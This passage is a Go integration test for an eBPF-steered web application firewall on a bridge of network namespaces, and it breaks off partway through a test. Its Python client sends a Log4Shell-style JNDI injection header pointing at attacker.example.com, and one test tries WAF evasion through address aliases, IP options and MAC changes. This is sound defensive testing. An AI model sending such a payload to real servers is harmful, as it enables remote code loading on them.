//go:build ebpf_load && !containarium_client

// The in-host WAF end to end on a real kernel (#4084, slice S9 of #662): the
// real network-policy enforcer reconciling the real netpolicy programs, nft,
// routes and bridge FDB, and the real WAF proxy and heartbeat. Only the Incus
// inventory is a fake. Boxes are network namespaces on one Linux bridge:
//
//	a1, a2  tenant alice (client, server)
//	b1, b2  tenant bob   (client, server)
//	e1      tenant eve   (a bystander on the same bridge)
//
// It changes bridge, nftables and routing state: run it only on a throwaway
// host (.github/workflows/ebpf-load.yml), never on one that matters.
package server

import (
	"bufio"
	"context"
	"errors"
	"fmt"
	"io"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strconv"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/footprintai/containarium/internal/events"
	"github.com/footprintai/containarium/internal/netbpf"
	"github.com/footprintai/containarium/internal/waf"
	"github.com/footprintai/containarium/internal/wafpolicy"
	"github.com/footprintai/containarium/pkg/core/incus"
	pb "github.com/footprintai/containarium/pkg/pb/containarium/v1"
)

const (
	wafdBridge    = "wafd-br0"
	wafdBridgeMAC = "02:00:00:00:fa:01"
	wafdGateway   = "10.250.140.1"
	wafdObject    = "../netbpf/netpolicy.bpf.o"
	wafdPort      = 8680 // flagged
	wafdOther     = 8681 // never flagged
	wafdAlias     = "10.250.140.22"
	// wafdPinDir is where a pinned enforcer keeps its programs (#4099).
	wafdPinDir = "/sys/fs/bpf/containarium/wafd-netpolicy"
)

type wafdBoxSpec struct {
	name, tenant, ip, mac string
}

var wafdBoxes = []wafdBoxSpec{
	{"a1", "alice", "10.250.140.2", "02:00:00:00:fa:02"},
	{"a2", "alice", "10.250.140.3", "02:00:00:00:fa:03"},
	{"b1", "bob", "10.250.140.4", "02:00:00:00:fa:04"},
	{"b2", "bob", "10.250.140.5", "02:00:00:00:fa:05"},
	{"e1", "eve", "10.250.140.9", "02:00:00:00:fa:09"},
}

func wafdSpec(name string) wafdBoxSpec {
	for _, b := range wafdBoxes {
		if b.name == name {
			return b
		}
	}
	panic("no box " + name)
}

func wafdNS(name string) string   { return "wafd-" + name }
func wafdVeth(name string) string { return "wafd-h-" + name }

func wafdRun(t *testing.T, args ...string) string {
	t.Helper()
	out, err := exec.Command(args[0], args[1:]...).CombinedOutput() // #nosec G204 -- fixed argv from this file
	if err != nil {
		t.Fatalf("%v: %v\n%s", args, err, out)
	}
	return string(out)
}

func wafdBestEffort(args ...string) {
	_ = exec.Command(args[0], args[1:]...).Run() // #nosec G204 -- fixed argv from this file
}

func wafdIn(t *testing.T, box string, args ...string) string {
	t.Helper()
	return wafdRun(t, append([]string{"ip", "netns", "exec", wafdNS(box)}, args...)...)
}

func wafdTeardown() {
	for _, b := range wafdBoxes {
		wafdBestEffort("ip", "netns", "delete", wafdNS(b.name))
		wafdBestEffort("ip", "link", "delete", wafdVeth(b.name))
	}
	wafdBestEffort("ip", "link", "delete", wafdBridge)
	_ = newWafHostPlumbing().Remove(context.Background())
	wafdBestEffort("iptables", "-D", "FORWARD", "-i", wafdBridge, "-o", wafdBridge, "-j", "ACCEPT")
}

func wafdSysctl(t *testing.T, path, value string) {
	t.Helper()
	prev, err := os.ReadFile(path) // #nosec G304 -- procfs path from this file
	if err != nil {
		t.Fatalf("read %s: %v", path, err)
	}
	t.Cleanup(func() { _ = os.WriteFile(path, prev, 0o644) })        // #nosec G306 G703 -- procfs
	if err := os.WriteFile(path, []byte(value), 0o644); err != nil { // #nosec G306 -- procfs
		t.Fatalf("write %s: %v", path, err)
	}
}

func wafdTopology(t *testing.T, bridgeNetfilter bool) {
	t.Helper()
	wafdTeardown()
	t.Cleanup(wafdTeardown)
	for _, mod := range []string{"br_netfilter", "nft_tproxy"} {
		wafdRun(t, "modprobe", mod)
	}
	wafdSysctl(t, "/proc/sys/net/bridge/bridge-nf-call-iptables", map[bool]string{true: "1", false: "0"}[bridgeNetfilter])

	wafdRun(t, "ip", "link", "add", wafdBridge, "address", wafdBridgeMAC, "type", "bridge")
	wafdRun(t, "ip", "addr", "add", wafdGateway+"/24", "dev", wafdBridge)
	wafdRun(t, "ip", "link", "set", wafdBridge, "up")
	for _, b := range wafdBoxes {
		ns, host, peer := wafdNS(b.name), wafdVeth(b.name), "wafd-p-"+b.name
		wafdRun(t, "ip", "netns", "add", ns)
		wafdRun(t, "ip", "link", "add", host, "type", "veth", "peer", "name", peer)
		wafdRun(t, "ip", "link", "set", peer, "netns", ns)
		wafdRun(t, "ip", "link", "set", host, "master", wafdBridge)
		wafdRun(t, "ip", "link", "set", host, "up")
		// No IPv6 chatter, which would keep re-teaching the bridge a box's MAC.
		wafdIn(t, b.name, "sh", "-c", "echo 1 > /proc/sys/net/ipv6/conf/all/disable_ipv6")
		wafdIn(t, b.name, "ip", "link", "set", "lo", "up")
		wafdIn(t, b.name, "ip", "link", "set", peer, "name", "eth0")
		wafdIn(t, b.name, "ip", "link", "set", "eth0", "address", b.mac)
		wafdIn(t, b.name, "ip", "addr", "add", b.ip+"/24", "dev", "eth0")
		wafdIn(t, b.name, "ip", "link", "set", "eth0", "up")
		wafdIn(t, b.name, "ip", "route", "add", "default", "via", wafdGateway)
	}
	// A bridge manager accepts its own bridge; a runner with Docker would not.
	wafdRun(t, "iptables", "-I", "FORWARD", "-i", wafdBridge, "-o", wafdBridge, "-j", "ACCEPT")
}

// wafdInventory is the only fake: the boxes as Incus would report them.
type wafdInventory struct {
	// dhcp: the NIC has no ipv4.address, so the host knows a box's address only
	// while the bridge's lease file lists it.
	dhcp bool
	// down makes listing the boxes fail.
	down *atomic.Bool
}

func (i wafdInventory) ListContainers() ([]incus.ContainerInfo, error) {
	if i.down.Load() {
		return nil, errors.New("incus is not answering")
	}
	var out []incus.ContainerInfo
	for _, b := range wafdBoxes {
		out = append(out, incus.ContainerInfo{Name: b.name, Tenant: b.tenant, State: "Running", IPAddress: b.ip})
	}
	return out, nil
}

func (wafdInventory) GetRawInstance(name string) (map[string]string, string, error) {
	return map[string]string{
		"volatile.eth0.host_name": wafdVeth(name),
		"volatile.eth0.hwaddr":    wafdSpec(name).mac,
	}, "", nil
}

func (i wafdInventory) GetRawInstanceDevices(name string) (map[string]map[string]string, error) {
	nic := map[string]string{"type": "nic", "network": wafdBridge}
	if !i.dhcp {
		nic["ipv4.address"] = wafdSpec(name).ip
	}
	return map[string]map[string]string{"eth0": nic}, nil
}

type wafdEnv struct {
	t        *testing.T
	enforcer *NetworkPolicyEnforcer
	steerer  *wafSteerer
	policies WafPolicyStore
	network  NetworkPolicyStore
	setPath  string
	proxy    *waf.Server
	// frozen makes the running WAF process stop beating, as a hung one would.
	frozen    atomic.Bool
	stopProxy func()
	// inventoryDown makes the enforcer's passes fail at their first step.
	inventoryDown atomic.Bool
	// networkDown makes them fail at reading the network policies.
	networkDown atomic.Bool
	// policiesDown makes the WAF policies unreadable to the steerer.
	policiesDown atomic.Bool
	leaseDir     string
}

type wafdNetworkStore struct {
	NetworkPolicyStore
	down *atomic.Bool
}

func (s wafdNetworkStore) List(ctx context.Context) ([]*pb.NetworkPolicy, error) {
	if s.down.Load() {
		return nil, errors.New("store is not answering")
	}
	return s.NetworkPolicyStore.List(ctx)
}

// leases writes the bridge's DHCP lease file for every box but the released
// ones, which keep using their address.
func (e *wafdEnv) leases(released ...string) {
	e.t.Helper()
	var b strings.Builder
	for _, box := range wafdBoxes {
		if !slices.Contains(released, box.name) {
			fmt.Fprintf(&b, "0 %s %s %s *\n", box.mac, box.ip, box.name)
		}
	}
	dir := filepath.Join(e.leaseDir, wafdBridge)
	if err := os.MkdirAll(dir, 0o750); err != nil {
		e.t.Fatal(err)
	}
	tmp := filepath.Join(dir, "leases.tmp")
	if err := os.WriteFile(tmp, []byte(b.String()), 0o600); err != nil {
		e.t.Fatal(err)
	}
	if err := os.Rename(tmp, filepath.Join(dir, "dnsmasq.leases")); err != nil {
		e.t.Fatal(err)
	}
}

type wafdOptions struct {
	hostArmed       bool
	bridgeNetfilter bool
	// host replaces the real host plumbing (to leave something out of it).
	host wafSteerHost
	// dhcp gives the boxes leases rather than static addresses.
	dhcp bool
	// pinned makes the enforcer pin its programs, as the daemon does.
	pinned bool
}

// wafdStart builds the boxes, their HTTP servers and a running enforcer with no
// WAF policy and no WAF process yet.
func wafdStart(t *testing.T, o wafdOptions) *wafdEnv {
	t.Helper()
	wafdTopology(t, o.bridgeNetfilter)
	for _, box := range []string{"a2", "b2"} {
		wafdServe(t, box)
	}

	env := &wafdEnv{
		t: t, policies: NewMemWafPolicyStore(),
		setPath: filepath.Join(t.TempDir(), "steer-set.json"),
	}
	env.network = wafdNetworkStore{NewMemNetworkPolicyStore(), &env.networkDown}
	for _, tenant := range []string{"alice", "bob", "eve"} {
		env.setNetworkPolicy(tenant, pb.NetworkPolicyMode_NETWORK_POLICY_MODE_LOG_ONLY, true)
	}
	if o.dhcp {
		env.leaseDir = t.TempDir()
		env.leases()
	}
	if o.pinned {
		unpin := func() { _, _ = netbpf.RemovePins(wafdPinDir) }
		unpin()
		t.Cleanup(unpin) // after the last daemon stopped: it may leave its programs attached
	}
	env.startDaemon(o, NewMemTenantRegistry())
	t.Cleanup(func() {
		if t.Failed() {
			wafdDiagnostics(t, env)
		}
	})
	return env
}

// startDaemon starts what a daemon process runs: an enforcer and a steerer with
// no memory of an earlier one.
func (e *wafdEnv) startDaemon(o wafdOptions, registry TenantRegistry) {
	e.t.Helper()
	e.startDaemonWhile(o, registry, func(func() bool) {})
}

// startDaemonWhile runs meanwhile on the test's goroutine while the daemon
// starts on another; meanwhile returns once its argument says the start is over.
func (e *wafdEnv) startDaemonWhile(o wafdOptions, registry TenantRegistry, meanwhile func(started func() bool)) {
	e.t.Helper()
	if o.host == nil {
		o.host = newWafHostPlumbing()
	}
	e.steerer = newWafSteerer(wafSteererConfig{
		Policies: func() WafPolicyStore {
			if e.policiesDown.Load() {
				return nil
			}
			return e.policies
		},
		HostArmed: o.hostArmed,
		SetPath:   e.setPath,
		Host:      o.host,
	})
	inventory := wafdInventory{dhcp: o.dhcp, down: &e.inventoryDown}
	e.enforcer = NewNetworkPolicyEnforcer(wafdObject, e.network, registry, inventory, nil, events.GetBus(), o.hostArmed)
	e.enforcer.leaseDir = e.leaseDir
	e.enforcer.interval = 500 * time.Millisecond
	e.enforcer.SetWAFSteerer(e.steerer)
	if o.pinned {
		e.enforcer.SetPinDir(wafdPinDir)
	}
	e.t.Cleanup(e.enforcer.Stop)
	result := make(chan error, 1)
	go func(enforcer *NetworkPolicyEnforcer) { result <- enforcer.Start(context.Background()) }(e.enforcer)
	var err error
	over := false
	meanwhile(func() bool {
		select {
		case err = <-result:
			over = true
		default:
		}
		return over
	})
	if !over {
		err = <-result
	}
	if err != nil {
		e.t.Fatalf("enforcer: %v", err)
	}
}

func wafdDiagnostics(t *testing.T, env *wafdEnv) {
	for _, args := range [][]string{
		{"uname", "-r"}, {"nft", "list", "ruleset"}, {"ip", "rule", "show"},
		{"ip", "route", "show", "table", wafRouteTableID}, {"bridge", "fdb", "show", "br", wafdBridge}, {"ss", "-tan"},
		{"cat", env.setPath},
	} {
		out, err := exec.Command(args[0], args[1:]...).CombinedOutput() // #nosec G204 -- fixed argv
		t.Logf("$ %s (err=%v)\n%s", strings.Join(args, " "), err, out)
	}
	if l := env.enforcer.loader; l != nil {
		st, err := l.WAFStats()
		t.Logf("waf stats: %+v %v", st, err)
	}
	if env.proxy != nil {
		t.Logf("proxy stats: %+v", env.proxy.Stats())
	}
}

func (e *wafdEnv) setNetworkPolicy(tenant string, mode pb.NetworkPolicyMode, allowIntra bool) {
	e.t.Helper()
	if err := e.network.Set(context.Background(), &pb.NetworkPolicy{Tenant: tenant, Mode: mode, AllowIntraTenant: allowIntra}); err != nil {
		e.t.Fatal(err)
	}
}

func (e *wafdEnv) setWAF(tenant string, mode pb.WafMode, failure pb.WafFailureMode) {
	e.t.Helper()
	p, err := wafpolicy.Normalize(&pb.TenantWafPolicy{Tenant: tenant, Mode: mode, FailureMode: failure, IntraTenantPorts: []uint32{wafdPort}})
	if err != nil {
		e.t.Fatal(err)
	}
	if err := e.policies.Set(context.Background(), p); err != nil {
		e.t.Fatal(err)
	}
}

type wafdBeat struct {
	hb     *netbpf.WAFHeartbeat
	frozen *atomic.Bool
}

func (b wafdBeat) Beat(v uint64) error {
	if b.frozen.Load() {
		return nil
	}
	return b.hb.Beat(v)
}

// startProxy runs the pieces `containarium waf serve` runs.
func (e *wafdEnv) startProxy() {
	e.t.Helper()
	ln, err := waf.NewTransparentListener(fmt.Sprintf(":%d", wafpolicy.DefaultListenPort))
	if err != nil {
		e.t.Fatalf("listen: %v", err)
	}
	hb, err := netbpf.OpenWAFHeartbeat(netbpf.WAFHeartbeatPin)
	if err != nil {
		e.t.Fatalf("heartbeat: %v", err)
	}
	e.proxy = &waf.Server{}
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan struct{}, 3)
	proxy, addr := e.proxy, ln.Addr().String()
	go func() { proxy.WatchSteerFile(ctx, e.setPath, 200*time.Millisecond); done <- struct{}{} }()
	go func() {
		waf.RunHeartbeat(ctx, wafdBeat{hb, &e.frozen}, 500*time.Millisecond,
			func(ctx context.Context) error { return proxy.CheckHealth(ctx, addr) }, waf.MonotonicNanos)
		done <- struct{}{}
	}()
	go func() {
		if err := proxy.Serve(ctx, ln); err != nil {
			e.t.Errorf("proxy: %v", err)
		}
		done <- struct{}{}
	}()
	var stopped atomic.Bool
	e.stopProxy = func() {
		if stopped.Swap(true) {
			return
		}
		cancel()
		for range 3 {
			<-done
		}
		_ = hb.Close()
	}
	e.t.Cleanup(e.stopProxy)
}

// waitState polls the status the API would report.
func (e *wafdEnv) waitState(tenant string, want pb.WafPlaneState) {
	e.t.Helper()
	wafdEventually(e.t, fmt.Sprintf("%s intra-tenant state %v", tenant, want), func() (bool, string) {
		p, err := e.policies.Get(context.Background(), tenant)
		if err != nil {
			return false, err.Error()
		}
		got := e.steerer.State(tenant, p)
		return got == want, got.String()
	})
}

func wafdEventually(t *testing.T, what string, check func() (bool, string)) {
	t.Helper()
	deadline := time.Now().Add(60 * time.Second)
	for {
		ok, got := check()
		if ok {
			return
		}
		if time.Now().After(deadline) {
			t.Fatalf("timed out waiting for %s; last: %s", what, got)
		}
		time.Sleep(200 * time.Millisecond)
	}
}

func (e *wafdEnv) stats() netbpf.WAFStats {
	e.t.Helper()
	st, err := e.enforcer.loader.WAFStats()
	if err != nil {
		e.t.Fatal(err)
	}
	return st
}

// wafdServerScript answers every request with the address it saw, keeping the
// connection open.
const wafdServerScript = `
import sys, threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
class H(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    def do_GET(self):
        body = ("peer=%s" % self.client_address[0]).encode()
        self.send_response(200)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)
    def log_message(self, *a):
        pass
servers = [ThreadingHTTPServer((sys.argv[1], int(p)), H) for p in sys.argv[2:]]
for s in servers[1:]:
    threading.Thread(target=s.serve_forever, daemon=True).start()
print("ready", flush=True)
servers[0].serve_forever()
`

// wafdClientScript sends one request per line of stdin ("benign" or "attack")
// on one connection, and prints the status and body of each answer.
const wafdClientScript = `
import socket, sys
host, port, source, options = sys.argv[1], int(sys.argv[2]), sys.argv[3], sys.argv[4]
s = socket.socket()
s.settimeout(4)
if options == "ipoptions":
    s.setsockopt(socket.IPPROTO_IP, socket.IP_OPTIONS, b"\x01\x01\x01\x01")
if source:
    s.bind((source, 0))
try:
    s.connect((host, port))
    print("connected", flush=True)
except OSError as e:
    print("error connect %s" % e, flush=True)
    sys.exit(0)
f = s.makefile("rb")
for line in sys.stdin:
    extra = "X-Api-Version: ${jndi:ldap://attacker.example.com/a}\r\n" if line.strip() == "attack" else ""
    try:
        s.sendall(("GET / HTTP/1.1\r\nHost: app.example.com\r\nUser-Agent: t\r\n" + extra + "\r\n").encode())
        status = f.readline().decode().split()
        length = 0
        while True:
            h = f.readline().decode().strip()
            if not h:
                break
            if h.lower().startswith("content-length:"):
                length = int(h.split(":", 1)[1])
        body = f.read(length).decode(errors="replace")
        print("%s %s" % (status[1], body.split("\n")[0]), flush=True)
    except (OSError, IndexError) as e:
        print("error request %s" % e, flush=True)
`

func wafdServe(t *testing.T, box string) {
	t.Helper()
	cmd := exec.Command("ip", "netns", "exec", wafdNS(box), "python3", "-c", wafdServerScript, // #nosec G204 -- fixed argv, constant script
		wafdSpec(box).ip, strconv.Itoa(wafdPort), strconv.Itoa(wafdOther))
	out, err := cmd.StdoutPipe()
	if err != nil {
		t.Fatal(err)
	}
	cmd.Stderr = os.Stderr
	if err := cmd.Start(); err != nil {
		t.Fatalf("start server in %s: %v", box, err)
	}
	t.Cleanup(func() { _ = cmd.Process.Kill(); _ = cmd.Wait() })
	if line, err := bufio.NewReader(out).ReadString('\n'); err != nil || line != "ready\n" {
		t.Fatalf("server in %s: %q %v", box, line, err)
	}
}

// wafdConn is one client connection held open in a box.
type wafdConn struct {
	t   *testing.T
	in  io.WriteCloser
	out *bufio.Reader
}

type wafdDial struct {
	from, to string
	port     int
	source   string
	options  string
}

// open connects. ok is false when the connection could not be made.
func wafdOpen(t *testing.T, d wafdDial) (*wafdConn, bool) {
	t.Helper()
	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Minute)
	cmd := exec.CommandContext(ctx, "ip", "netns", "exec", wafdNS(d.from), "python3", "-c", wafdClientScript, // #nosec G204 -- fixed argv, constant script
		wafdSpec(d.to).ip, strconv.Itoa(d.port), d.source, d.options)
	in, err := cmd.StdinPipe()
	if err != nil {
		t.Fatal(err)
	}
	out, err := cmd.StdoutPipe()
	if err != nil {
		t.Fatal(err)
	}
	cmd.Stderr = os.Stderr
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = in.Close(); _ = cmd.Wait(); cancel() })
	c := &wafdConn{t: t, in: in, out: bufio.NewReader(out)}
	return c, c.line() == "connected"
}

func (c *wafdConn) line() string {
	c.t.Helper()
	line, err := c.out.ReadString('\n')
	if err != nil {
		c.t.Fatalf("client: %q %v", line, err)
	}
	return strings.TrimSpace(line)
}

// do sends "benign" or "attack" and returns "<status> <body>" or "error ...".
func (c *wafdConn) do(kind string) string {
	c.t.Helper()
	if _, err := io.WriteString(c.in, kind+"\n"); err != nil {
		c.t.Fatal(err)
	}
	return c.line()
}

func wafdDirect(client string) string { return "200 peer=" + wafdSpec(client).ip }

const wafdViaProxy = "200 peer=" + wafdGateway

// attack opens a connection and sends the exploit on it; "refused" when the
// connection cannot be made.
func wafdAttack(t *testing.T, d wafdDial) string {
	t.Helper()
	c, ok := wafdOpen(t, d)
	if !ok {
		return "refused"
	}
	return c.do("attack")
}

func wafdExpectAttack(t *testing.T, phase string, d wafdDial, want string) {
	t.Helper()
	got := wafdAttack(t, d)
	if want == "403" && strings.HasPrefix(got, "403") {
		return
	}
	if got != want {
		t.Fatalf("%s: %s -> %s:%d = %q, want %q", phase, d.from, d.to, d.port, got, want)
	}
}

var (
	wafdAlice = wafdDial{from: "a1", to: "a2", port: wafdPort}
	wafdBob   = wafdDial{from: "b1", to: "b2", port: wafdPort}
)

func wafdWithPort(d wafdDial, port int) wafdDial { d.port = port; return d }

func runWafdTwoTenants(t *testing.T, bridgeNetfilter bool) {
	env := wafdStart(t, wafdOptions{hostArmed: true, bridgeNetfilter: bridgeNetfilter})

	// Control: with the WAF off the attack reaches the server.
	wafdExpectAttack(t, "control", wafdAlice, wafdDirect("a1"))
	wafdExpectAttack(t, "control", wafdBob, wafdDirect("b1"))
	before, ok := wafdOpen(t, wafdAlice)
	if !ok || before.do("benign") != wafdDirect("a1") {
		t.Fatal("control: no connection to hold open")
	}

	// alice opts in; bob does not.
	env.startProxy()
	env.setWAF("alice", pb.WafMode_WAF_MODE_BLOCK, pb.WafFailureMode_WAF_FAILURE_MODE_OPEN)
	env.waitState("alice", pb.WafPlaneState_WAF_PLANE_STATE_APPLIED)
	if s := env.proxy.Stats(); s.Accepted != 0 {
		t.Fatalf("the proxy accepted %d connections before any flagged one", s.Accepted)
	}

	wafdExpectAttack(t, "opted in", wafdAlice, "403")
	kept, ok := wafdOpen(t, wafdAlice)
	if !ok {
		t.Fatal("opted in: no connection")
	}
	if got := kept.do("benign"); got != wafdViaProxy {
		t.Fatalf("opted in, benign: %q, want %q", got, wafdViaProxy)
	}
	// Every request on the connection is inspected, not only the first.
	if got := kept.do("attack"); !strings.HasPrefix(got, "403") {
		t.Fatalf("second request on a connection: %q, want 403", got)
	}
	if got := before.do("attack"); got != wafdDirect("a1") {
		t.Fatalf("a connection opened before the opt-in: %q, want it still direct and not reset", got)
	}

	// Nothing else is steered.
	accepted := env.proxy.Stats().Accepted
	steered := env.stats().Steered
	wafdExpectAttack(t, "unflagged port", wafdWithPort(wafdAlice, wafdOther), wafdDirect("a1"))
	wafdExpectAttack(t, "tenant not opted in", wafdBob, wafdDirect("b1"))
	wafdExpectAttack(t, "cross-tenant", wafdDial{from: "b1", to: "a2", port: wafdPort}, wafdDirect("b1"))
	if got := env.proxy.Stats().Accepted; got != accepted {
		t.Fatalf("unflagged traffic reached the proxy: accepts %d -> %d", accepted, got)
	}
	if got := env.stats().Steered; got != steered {
		t.Fatalf("unflagged traffic was steered: %d -> %d", steered, got)
	}
	t.Logf("opted in: kernel %+v, proxy %+v", env.stats(), env.proxy.Stats())

	// A packet the network policy drops is not steered.
	env.setNetworkPolicy("alice", pb.NetworkPolicyMode_NETWORK_POLICY_MODE_ENFORCE, false)
	wafdEventually(t, "intra-tenant drop", func() (bool, string) {
		got := wafdAttack(t, wafdWithPort(wafdAlice, wafdOther))
		return got == "refused", got
	})
	steered = env.stats().Steered
	wafdExpectAttack(t, "denied by network policy", wafdAlice, "refused")
	if got := env.stats().Steered; got != steered {
		t.Fatalf("a dropped connection was steered: %d -> %d", steered, got)
	}
	env.setNetworkPolicy("alice", pb.NetworkPolicyMode_NETWORK_POLICY_MODE_ENFORCE, true)
	wafdEventually(t, "intra-tenant allowed again", func() (bool, string) {
		got := wafdAttack(t, wafdAlice)
		return strings.HasPrefix(got, "403"), got
	})
	// Enforcing, both legs of an inspected connection still pass: box to proxy
	// and proxy to box.
	enforced, ok := wafdOpen(t, wafdAlice)
	if !ok {
		t.Fatal("enforcing: no connection")
	}
	if got := enforced.do("benign"); got != wafdViaProxy {
		t.Fatalf("enforcing, benign: %q, want %q", got, wafdViaProxy)
	}

	// Removing the policy removes steering, and resets nothing.
	live, ok := wafdOpen(t, wafdAlice)
	if !ok || live.do("benign") != wafdViaProxy {
		t.Fatal("no steered connection to hold open")
	}
	if err := env.policies.Delete(context.Background(), "alice"); err != nil {
		t.Fatal(err)
	}
	wafdEventually(t, "steering removed", func() (bool, string) {
		got := wafdAttack(t, wafdAlice)
		return got == wafdDirect("a1"), got
	})
	if got := live.do("benign"); got != wafdViaProxy {
		t.Fatalf("established steered connection after the opt-out: %q, want %q (not reset)", got, wafdViaProxy)
	}

	// Stopping the enforcer leaves no rule or route behind.
	env.enforcer.Stop()
	if out, err := exec.Command("nft", "list", "table", "ip", wafNftTableName).CombinedOutput(); err == nil {
		t.Fatalf("nft table left behind:\n%s", out)
	}
	if rules := wafdRun(t, "ip", "rule", "show"); strings.Contains(rules, "fwmark "+wafMark) {
		t.Fatalf("fwmark rule left behind:\n%s", rules)
	}
}

func TestWAFDatapath_TwoTenants_BridgeNetfilterOff(t *testing.T) { runWafdTwoTenants(t, false) }

func TestWAFDatapath_TwoTenants_BridgeNetfilterOn(t *testing.T) { runWafdTwoTenants(t, true) }

// alice fails closed, bob fails open, and the WAF process is absent, then hung,
// then stopped.
func TestWAFDatapath_ProcessDown(t *testing.T) {
	env := wafdStart(t, wafdOptions{hostArmed: true, bridgeNetfilter: true})
	env.setWAF("alice", pb.WafMode_WAF_MODE_BLOCK, pb.WafFailureMode_WAF_FAILURE_MODE_CLOSED)
	env.setWAF("bob", pb.WafMode_WAF_MODE_BLOCK, pb.WafFailureMode_WAF_FAILURE_MODE_OPEN)

	down := func(phase string) {
		t.Helper()
		wafdEventually(t, phase+": alice refused", func() (bool, string) {
			got := wafdAttack(t, wafdAlice)
			return got == "refused", got
		})
		wafdExpectAttack(t, phase+": bob fails open", wafdBob, wafdDirect("b1"))
		wafdExpectAttack(t, phase+": alice's other port", wafdWithPort(wafdAlice, wafdOther), wafdDirect("a1"))
		env.waitState("alice", pb.WafPlaneState_WAF_PLANE_STATE_DEGRADED)
	}
	up := func(phase string) {
		t.Helper()
		env.waitState("alice", pb.WafPlaneState_WAF_PLANE_STATE_APPLIED)
		env.waitState("bob", pb.WafPlaneState_WAF_PLANE_STATE_APPLIED)
		wafdExpectAttack(t, phase+": alice", wafdAlice, "403")
		wafdExpectAttack(t, phase+": bob", wafdBob, "403")
	}

	// Flagged and fail-open both need the pass that flags bob's boxes.
	env.waitState("bob", pb.WafPlaneState_WAF_PLANE_STATE_DEGRADED)
	down("never started")
	env.startProxy()
	up("started")

	env.frozen.Store(true) // hung: the last beat just gets old
	time.Sleep(netbpf.WAFHeartbeatStale + 2*time.Second)
	down("hung")
	env.frozen.Store(false)
	up("recovered")

	env.stopProxy() // writes 0
	down("stopped")
	t.Logf("kernel %+v", env.stats())
	if st := env.stats(); st.Dropped == 0 || st.Bypassed == 0 {
		t.Fatalf("kernel counters %+v, want drops and bypasses", st)
	}
}

// Without the host's enforce switch a block policy only detects, whatever its
// failure mode.
func TestWAFDatapath_HostNotArmed(t *testing.T) {
	env := wafdStart(t, wafdOptions{hostArmed: false, bridgeNetfilter: true})
	env.startProxy()
	env.setWAF("alice", pb.WafMode_WAF_MODE_BLOCK, pb.WafFailureMode_WAF_FAILURE_MODE_CLOSED)
	env.waitState("alice", pb.WafPlaneState_WAF_PLANE_STATE_APPLIED)

	wafdExpectAttack(t, "detect", wafdAlice, wafdViaProxy)
	if s := env.proxy.Stats(); s.Detected != 1 || s.Blocked != 0 {
		t.Fatalf("proxy stats %+v, want 1 detection and no block", s)
	}
	env.stopProxy()
	wafdExpectAttack(t, "process down, not armed", wafdAlice, wafdDirect("a1"))
	if st := env.stats(); st.Dropped != 0 {
		t.Fatalf("dropped %d packets with the host not armed", st.Dropped)
	}
}

// A box that tries to get around the WAF is refused by a blocking tenant even
// when it fails open, and passes under detect.
func TestWAFDatapath_Dodging(t *testing.T) {
	env := wafdStart(t, wafdOptions{hostArmed: true, bridgeNetfilter: true})
	env.startProxy()

	const otherMAC = "02:00:00:00:fa:fe"
	// Every neighbour cache is flushed with the change: a server still holding
	// the other MAC would answer into the void and look like a refusal.
	setMAC := func(mac string) {
		wafdIn(t, "a1", "ip", "link", "set", "eth0", "address", mac)
		wafdIn(t, "a1", "ip", "neigh", "flush", "dev", "eth0")
		wafdIn(t, "a2", "ip", "neigh", "flush", "dev", "eth0")
		wafdRun(t, "ip", "neigh", "flush", "dev", wafdBridge)
	}
	wafdIn(t, "a1", "ip", "addr", "add", wafdAlias+"/24", "dev", "eth0")
	alias, options := wafdAlice, wafdAlice
	alias.source, options.options = wafdAlias, "ipoptions"

	// run makes each attempt against the flagged port. refused says whether it
	// is dropped or goes through direct.
	run := func(phase string, refused bool) {
		t.Helper()
		flagged := func(direct string) string {
			if refused {
				return "refused"
			}
			return direct
		}
		aliasPeer := "200 peer=" + wafdAlias
		wafdExpectAttack(t, phase+": second address, unflagged", wafdWithPort(alias, wafdOther), aliasPeer)
		wafdExpectAttack(t, phase+": second address", alias, flagged(aliasPeer))
		// IP options hide the port from the program, so every port is treated
		// as possibly the flagged one.
		wafdExpectAttack(t, phase+": IP options, unflagged", wafdWithPort(options, wafdOther), flagged(wafdDirect("a1")))
		wafdExpectAttack(t, phase+": IP options", options, flagged(wafdDirect("a1")))
		setMAC(otherMAC)
		defer setMAC(wafdSpec("a1").mac)
		wafdExpectAttack(t, phase+": other MAC, unflagged", wafdWithPort(wafdAlice, wafdOther), wafdDirect("a1"))
		wafdExpectAttack(t, phase+": other MAC", wafdAlice, flagged(wafdDirect("a1")))
	}
	// Control: before any WAF policy each attempt connects, so a refusal below
	// is the WAF's.
	run("off", false)

	env.setWAF("alice", pb.WafMode_WAF_MODE_BLOCK, pb.WafFailureMode_WAF_FAILURE_MODE_OPEN)
	env.waitState("alice", pb.WafPlaneState_WAF_PLANE_STATE_APPLIED)
	wafdExpectAttack(t, "steered", wafdAlice, "403")
	dropped := env.stats().Dropped
	run("block", true)
	if got := env.stats().Dropped; got <= dropped {
		t.Fatalf("block: nothing counted as dropped (%d -> %d)", dropped, got)
	}

	env.setWAF("alice", pb.WafMode_WAF_MODE_DETECT, pb.WafFailureMode_WAF_FAILURE_MODE_OPEN)
	env.waitState("alice", pb.WafPlaneState_WAF_PLANE_STATE_APPLIED)
	run("detect", false)
}

// Root in a box can make the host forget its address, here by releasing the
// DHCP lease and going on using it. That must not take a box out of a blocking
// WAF, and a closed tenant goes on refusing a destination it happens to (#4093).
func TestWAFDatapath_AddressUnknown(t *testing.T) {
	env := wafdStart(t, wafdOptions{hostArmed: true, bridgeNetfilter: true, dhcp: true})
	env.startProxy()
	const (
		applied  = pb.WafPlaneState_WAF_PLANE_STATE_APPLIED
		degraded = pb.WafPlaneState_WAF_PLANE_STATE_DEGRADED
		block    = pb.WafMode_WAF_MODE_BLOCK
		open     = pb.WafFailureMode_WAF_FAILURE_MODE_OPEN
	)
	env.setWAF("alice", block, open)
	env.setWAF("bob", block, pb.WafFailureMode_WAF_FAILURE_MODE_CLOSED)
	healthy := func(phase string) {
		t.Helper()
		env.leases()
		env.waitState("alice", applied)
		env.waitState("bob", applied)
		wafdExpectAttack(t, phase+": alice", wafdAlice, "403")
